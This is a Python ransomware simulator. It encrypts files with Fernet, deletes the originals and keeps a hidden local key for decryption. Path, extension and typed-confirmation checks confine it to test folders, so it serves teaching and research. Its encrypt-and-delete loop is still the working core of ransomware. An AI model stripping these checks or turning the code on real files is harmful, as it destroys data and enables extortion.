import ctypes
import os
import argparse
from stat import FILE_ATTRIBUTE_HIDDEN
from cryptography.fernet import Fernet


ENCRYPTED_EXT = ".encrypted"
KEY_FILE = "poc_key.key"
ALLOWED_EXTENSIONS = (".poc_test",)

def main():
    parser = argparse.ArgumentParser(
        description="Ransomware PoC Simulator. Strictly for educational and research purposes. " \
        "If you are not sure, do not use it and do not under any circumstances select a non-test folder for encryption.",
        epilog="Example usage: python Ransomware_PoC.py -e ./test_directory"
    )

    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument('-e', '--encrypt', action='store_true', help='Encrypt the target directory')
    group.add_argument('-d', '--decrypt', action='store_true', help='Decrypt the target directory')

    parser.add_argument('-t', '--target', type=str, required=True, help='Path to the target directory')

    args = parser.parse_args()

    print("========================================")
    print("       RANSOMWARE PoC SIMULATOR         ")
    print("========================================")
    print("DISCLAIMER: For educational purposes only!\n"
    "If you are not sure, do not use it and do not under any circumstances select a non-test folder for encryption.")

    if not os.path.isdir(args.target):
        print(f"[-] Error: Directory '{args.target}' does not exist.")
        return

    absolute_target_path = os.path.abspath(args.target)
    if "POC_SAFE_ZONE" not in absolute_target_path:
        print("\n[ERROR]")
        print("This script will ONLY execute on directories containing 'POC_SAFE_ZONE' in their name.")
        print(f"Your target was: {absolute_target_path}")
        print("Create a folder named 'POC_SAFE_ZONE' and put your test files there.")
        return

    if args.encrypt:
        print(f"[*] TARGET: {absolute_target_path}")
        print("[!] WARNING: You are about to encrypt files in this directory.")
        
        confirm = input("Type 'I UNDERSTAND' to proceed: ")
        if confirm != "I UNDERSTAND":
            print("[-] Operation aborted by user.")
            return

        print(f"[*] Starting encryption...")
        process_directory(args.target, "encrypt")
    elif args.decrypt:
        print(f"[*] Unlocking target directory: {args.target}")
        process_directory(args.target, "decrypt")

def generate_key():
    if os.path.exists(KEY_FILE):
        if os.name == 'nt':
            ctypes.windll.kernel32.SetFileAttributesW(KEY_FILE, 128)

    key = Fernet.generate_key()
    with open(KEY_FILE, "wb") as file:
        file.write(key)
    
    if os.name == 'nt': 
        ctypes.windll.kernel32.SetFileAttributesW(KEY_FILE, 2)
    return key

def load_key():
    if not os.path.exists(KEY_FILE):
        print(f"[-] Error: Key file '{KEY_FILE}' not found!")
        return None
    with open(KEY_FILE, "rb") as file:
        return file.read()
    
def process_file(filepath, cipher, action):
    try:
        with open(filepath, "rb") as f:
            data = f.read()

        if action == "encrypt":
            processed_data = cipher.encrypt(data)
            new_filepath = filepath + ENCRYPTED_EXT
        else: # decrypt
            processed_data = cipher.decrypt(data)
            new_filepath = filepath.replace(ENCRYPTED_EXT, "")

        with open(new_filepath, "wb") as f:
            f.write(processed_data)
        os.remove(filepath)
        
        status = "Encrypted" if action == "encrypt" else "Decrypted"
        print(f"  [{status}] {os.path.basename(filepath)} -> {os.path.basename(new_filepath)}")
        return True
    except Exception as e:
        print(f"  [-] Error processing {filepath}: {e}")
        return False

def process_directory(target_dir, action):
    if action == "encrypt":
        key = generate_key()
        print(f"[+] New encryption key generated and saved as {KEY_FILE}")
    else:
        key = load_key()
        if not key:
            return
        print("[+] Key loaded successfully.")

    cipher = Fernet(key)
    processed_count = 0

    for root, _, files in os.walk(target_dir):
        for file in files:
            filepath = os.path.join(root, file)
            
            # --- (Safety Checks) ---
            if file == KEY_FILE or filepath.endswith('.py'):
                continue
                
            if action == "encrypt" and not filepath.endswith(ENCRYPTED_EXT):
                if not filepath.endswith(ALLOWED_EXTENSIONS):
                    print(f"[SKIPPED] {file} (Not in allowed extensions list)")
                    continue

                if process_file(filepath, cipher, "encrypt"):
                    processed_count += 1
                    
            elif action == "decrypt" and filepath.endswith(ENCRYPTED_EXT):
                if process_file(filepath, cipher, "decrypt"):
                    processed_count += 1
                
    print(f"[*] Operation complete. Processed {processed_count} files.")

if __name__ == "__main__":
    main()
